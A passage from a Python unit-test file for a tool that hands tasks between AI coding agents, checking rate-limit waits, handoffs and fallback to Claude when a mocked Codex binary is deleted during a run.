        self.set_plan([dict(ctx=1000, text="RELAY: NEXT 둘"), HANDOFF_STEP, dict(agent="codex", fail=True), dict(agent="codex", fail=True),
                       dict(ctx=1000, text="RELAY: DONE"), HANDOFF_STEP])
        rc, _ = self.run_main("run", "--repo", self.repo, "--task", self.task("일"), "--simulate-limit-after", "1")
        self.assertEqual((rc, self.state()["status"], self.slept), (0, "done", [30]))

    def test_codex_gone_when_a_real_limit_hits_needs_no_second_try_either(self):
        self.set_plan([dict(self.LIMIT, rate=self.rate(1, 100), tools=[dict(tool="Bash", input=dict(command=f"rm {self.bin}/codex"))]),
                       dict(self.CLAUDE, expect="하나"), HANDOFF_STEP])
        with mock_env(PATH=f"{self.bin}:/usr/bin:/bin"):
            rc, out = self.chat("하나")
        self.assertEqual((rc, len(self.slept)), (0, 1))
        self.assertIn("claude answers", out)
        self.assertNotIn("다시 말해 주세요", out)

    def test_codex_gone_during_the_run_needs_no_second_try(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command=f"rm {self.bin}/codex"))]), HANDOFF_STEP, self.CLAUDE, HANDOFF_STEP])
        with mock_env(PATH=f"{self.bin}:/usr/bin:/bin"):
            rc, out = self.chat("하나", "둘", args=("--simulate-limit-after", "1"))
        self.assertEqual((rc, set(self.agents())), (0, {"claude"}))
        self.assertNotIn("다시 말해 주세요", out)


if __name__ == "__main__":
    unittest.main()
